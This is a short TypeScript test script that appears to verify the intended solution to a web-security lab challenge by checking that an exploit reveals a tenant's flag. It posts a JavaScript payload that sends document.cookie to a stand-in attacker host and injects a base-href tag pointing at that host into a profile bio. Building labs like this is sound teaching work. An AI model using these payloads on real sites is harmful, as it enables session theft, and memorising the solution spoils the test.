import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/exploit-server', {
    html: "location.href='https://exploit.attacker.example/c?'+document.cookie",
  });
  await c.post('/site/profile', { bio: '<base href="https://exploit.attacker.example/">' });
  const r = await c.post('/exploit-server/deliver', {});
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
